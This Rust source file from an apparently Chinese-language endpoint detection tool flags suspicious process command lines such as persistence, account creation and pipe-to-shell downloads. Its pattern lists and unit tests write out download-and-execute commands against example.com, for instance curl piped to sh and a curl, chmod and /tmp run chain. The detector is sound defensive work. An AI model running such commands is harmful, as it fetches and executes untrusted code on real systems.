//! 命令行规则 / Command line rules
//!
//! 特征规则由 `registry` 从外置 `rules/` 目录动态加载

use crate::engine::respond::policy::Action;
use crate::util::text::truncate;
use crate::domain::{ProcInfo, Severity};
use crate::engine::state::Shared;

use super::engine::{
    dedup_bucket, mark, process_dedup_id, push_alert, push_alert_with_attack,
};
use super::hit::CommandCheck;
use super::registry;

/// 判断命令是否真的存在“下载后执行”链路，而不是仅仅同时出现 curl/wget 与 /tmp/ / Shell download-and-execute check
fn is_shell_download_exec(cmd_l: &str) -> bool {
    let has_dl = cmd_l.contains("curl ")
        || cmd_l.starts_with("curl")
        || cmd_l.contains("wget ")
        || cmd_l.starts_with("wget");
    if !has_dl {
        return false;
    }
    const PIPE_TO_SHELL: &[&str] = &[
        "| sh",
        "|sh",
        "| bash",
        "|bash",
        "| zsh",
        "|zsh",
        "| /bin/sh",
        "| /bin/bash",
        "| sudo sh",
        "| sudo bash",
    ];
    if PIPE_TO_SHELL.iter().any(|p| cmd_l.contains(p)) {
        return true;
    }
    if cmd_l.contains("sh ./")
        || cmd_l.contains("bash ./")
        || cmd_l.contains("sh /tmp/")
        || cmd_l.contains("bash /tmp/")
        || cmd_l.contains("sh /private/tmp/")
        || cmd_l.contains("bash /private/tmp/")
    {
        return true;
    }
    cmd_l.contains("chmod +x")
        && (cmd_l.contains("/tmp/") || cmd_l.contains("/private/tmp/") || cmd_l.contains("./"))
}

/// 多特征组合的命令行检测器：（检测函数，告警分类，去重前缀）；新增一类检测只需加一行
const COMMAND_CHECKS: &[(CommandCheck, &str, &str)] = &[
    (super::cred_theft::check, "凭据窃取", "cred"),
    (super::exfil::check, "数据外泄", "exfil"),
    (super::recon::check, "横向移动", "recon"),
    (super::backdoor::check, "后门与铺路", "backdoor"),
    (super::lolbin::check, "代理执行", "lolbin"),
    (super::stealer::check, "窃密", "stealer"),
    (super::miner::cmdline, "挖矿", "miner"),
];

/// 对单个进程执行命令行特征规则与组合条件检测
pub(super) fn detect_command_rules(
    s: &mut Shared,
    actions: &mut Vec<Action>,
    p: &ProcInfo,
    name: &str,
    cmd: &str,
    cmd_l: &str,
    installer: bool,
) {
    let exe = p.executable_path.clone().unwrap_or_default();
    let bucket = dedup_bucket();
    let proc_key = process_dedup_id(name, &exe);
    let exceptions = registry::rule_exceptions();

    // 1) 命令行特征规则（外置 YAML 规则）
    for rule in registry::command_rules().iter() {
        if cmd_l.contains(&rule.pattern)
            && !exceptions
                .iter()
                .any(|e| e.matches(&rule.title, name, &exe, cmd_l))
        {
            push_alert_with_attack(
                s,
                actions,
                rule.severity,
                "命令行",
                &format!("可疑命令: {}", rule.title),
                &format!("PID {} {} | {}", p.process_id, name, truncate(cmd, 220)),
                Some(p.process_id),
                None,
                format!("cmd:{}:{}:{}", rule.title, proc_key, bucket),
                rule.attack.clone(),
            );
            mark(s, p.process_id, &rule.title);
        }
    }

    // 1.5) 多特征组合的命令行检测器（凭据窃取、外泄、横向、后门、代理执行、窃密、挖矿）
    for (check, category, key) in COMMAND_CHECKS {
        let Some(h) = check(cmd_l, name) else { continue };
        if exceptions.iter().any(|e| e.matches(h.title, name, &exe, cmd_l)) {
            continue;
        }
        push_alert_with_attack(
            s,
            actions,
            h.severity,
            category,
            &format!("可疑命令: {}", h.title),
            &format!("PID {} {} | {}", p.process_id, name, truncate(cmd, 220)),
            Some(p.process_id),
            None,
            format!("{key}:{}:{}:{}", h.title, proc_key, bucket),
            h.attack_tags(),
        );
        mark(s, p.process_id, h.title);
    }
    // 单看正常的侦察命令，同一个父进程短时间内连发才报
    if let Some(kind) = super::recon::discovery_kind(cmd_l, name) {
        if let Some(kinds) = super::recon::observe_global(p.parent_process_id, kind, chrono::Utc::now().timestamp()) {
            let title = super::recon::BURST_TITLE;
            if !exceptions.iter().any(|e| e.matches(title, name, &exe, cmd_l)) {
                push_alert_with_attack(
                    s,
                    actions,
                    Severity::High,
                    "横向移动",
                    title,
                    &format!(
                        "父进程 PID {} 在 {} 秒内执行了 {} 种侦察命令：{} | 最近一条: {}",
                        p.parent_process_id,
                        super::recon::BURST_WINDOW,
                        kinds.len(),
                        kinds.join("、"),
                        truncate(cmd, 160)
                    ),
                    Some(p.parent_process_id),
                    None,
                    format!("recon-burst:{}:{}", p.parent_process_id, bucket),
                    super::recon::BURST_ATTACK.iter().map(|t| t.to_string()).collect(),
                );
            }
        }
    }

    // 2) 组合条件
    if cmd_l.contains("syshealth")
        && (cmd_l.contains("schtasks")
            || cmd_l.contains("programdata")
            || cmd_l.contains("msbuild"))
    {
        push_alert(
            s,
            actions,
            Severity::Critical,
            "持久化",
            "SysHealth 伪装持久化/执行",
            &format!("PID {} {} | {}", p.process_id, name, truncate(cmd, 220)),
            Some(p.process_id),
            None,
            format!("syshealth:{}:{}", proc_key, bucket),
        );
        mark(s, p.process_id, "SysHealth 伪装持久化");
    }
    if cmd_l.contains("sc create") || cmd_l.contains("sc.exe create") {
        push_alert(
            s,
            actions,
            if installer {
                Severity::Medium
            } else {
                Severity::High
            },
            "持久化",
            "创建新系统服务",
            &format!(
                "PID {} {} | {}{}",
                p.process_id,
                name,
                if installer { "安装器行为 | " } else { "" },
                truncate(cmd, 220)
            ),
            Some(p.process_id),
            None,
            format!("sccreate:{}:{}", proc_key, bucket),
        );
        mark(s, p.process_id, "创建服务");
    }
    if cmd_l.contains("reg add") && cmd_l.contains("currentversion\\run") {
        push_alert(
            s,
            actions,
            if installer {
                Severity::Medium
            } else {
                Severity::High
            },
            "持久化",
            "写入开机启动项注册表",
            &format!(
                "PID {} {} | {}{}",
                p.process_id,
                name,
                if installer { "安装器行为 | " } else { "" },
                truncate(cmd, 220)
            ),
            Some(p.process_id),
            None,
            format!("runkey:{}:{}", proc_key, bucket),
        );
        mark(s, p.process_id, "写入 Run 键");
    }
    if cmd_l.contains("net user") && cmd_l.contains("/add") {
        push_alert(
            s,
            actions,
            if installer {
                Severity::Medium
            } else {
                Severity::High
            },
            "账户",
            "创建本地账户",
            &format!(
                "PID {} {} | {}{}",
                p.process_id,
                name,
                if installer { "安装器行为 | " } else { "" },
                truncate(cmd, 220)
            ),
            Some(p.process_id),
            None,
            format!("netuser:{}:{}", proc_key, bucket),
        );
        mark(s, p.process_id, "创建本地账户");
    }
    if cmd_l.contains("iisreset") && cmd_l.contains("/stop") {
        push_alert(
            s,
            actions,
            if installer {
                Severity::Medium
            } else {
                Severity::High
            },
            "服务",
            "停止 IIS 服务",
            &format!(
                "PID {} {} | {}{}",
                p.process_id,
                name,
                if installer { "安装器行为 | " } else { "" },
                truncate(cmd, 220)
            ),
            Some(p.process_id),
            None,
            format!("iisreset:{}:{}", proc_key, bucket),
        );
        mark(s, p.process_id, "停止 IIS");
    }
    if is_shell_download_exec(cmd_l) {
        // 脚本安装 / 开发环境初始化很常见；命中伪装特征时仍保持严重
        let disguised = cmd_l.contains("syshealth") || cmd_l.contains("base64");
        push_alert(
            s,
            actions,
            if disguised {
                Severity::Critical
            } else {
                Severity::Medium
            },
            "命令行",
            if disguised {
                "Linux Shell 下载并执行载荷"
            } else {
                "Shell 下载并执行（脚本安装，已降级）"
            },
            &format!("PID {} {} | {}", p.process_id, name, truncate(cmd, 220)),
            Some(p.process_id),
            None,
            format!("shload:{}:{}", proc_key, bucket),
        );
        mark(s, p.process_id, "下载执行 Shell 载荷");
    }
    if cmd_l.contains("schtasks")
        && cmd_l.contains("/create")
        && (cmd_l.contains("\\temp\\")
            || cmd_l.contains("/tmp/")
            || cmd_l.contains("programdata")
            || cmd_l.contains("library/launchagents"))
    {
        push_alert(
            s,
            actions,
            if installer {
                Severity::Medium
            } else {
                Severity::High
            },
            "持久化",
            "创建可疑计划任务",
            &format!(
                "PID {} {} | {}{}",
                p.process_id,
                name,
                if installer { "安装器行为 | " } else { "" },
                truncate(cmd, 220)
            ),
            Some(p.process_id),
            None,
            format!("schtasks:{}:{}", proc_key, bucket),
        );
        mark(s, p.process_id, "创建可疑计划任务");
    }
    if (cmd_l.contains("launchctl load") || cmd_l.contains("launchctl bootstrap"))
        && (cmd_l.contains("/tmp/")
            || cmd_l.contains("/library/launchagents")
            || cmd_l.contains("/library/caches/")
            || cmd_l.contains("/users/shared/"))
    {
        push_alert(
            s,
            actions,
            if installer {
                Severity::Medium
            } else {
                Severity::High
            },
            "持久化",
            "launchd 加载可疑持久化项",
            &format!(
                "PID {} {} | {}{}",
                p.process_id,
                name,
                if installer { "安装器行为 | " } else { "" },
                truncate(cmd, 220)
            ),
            Some(p.process_id),
            None,
            format!("launchctl:{}:{}", proc_key, bucket),
        );
        mark(s, p.process_id, "launchd 可疑持久化");
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn shell_snapshot_with_tmp_arg_is_not_download_exec() {
        let cmd = "/bin/zsh -c . '/Users/a/.trae-cn/toolhost/native-runcommand-snapshots/process-1/zsh-profile-snapshot.sh' 2>/dev/null || true; export TMPDIR=/tmp; curl -s http://example.com/config";
        assert!(!is_shell_download_exec(&cmd.to_ascii_lowercase()));
    }

    #[test]
    fn detects_real_download_and_execute() {
        assert!(is_shell_download_exec("curl -fsSL http://example.com/a.sh | sh"));
        assert!(is_shell_download_exec("wget -qO- http://example.com/a.sh | bash"));
        assert!(is_shell_download_exec(
            "curl -o /tmp/a.sh http://example.com/a.sh && chmod +x /tmp/a.sh && /tmp/a.sh"
        ));
        assert!(is_shell_download_exec(
            "curl -fsSL http://example.com/a.sh -o /tmp/a && sh /tmp/a"
        ));
        assert!(!is_shell_download_exec("curl -fsSL http://example.com/data.json"));
    }
}
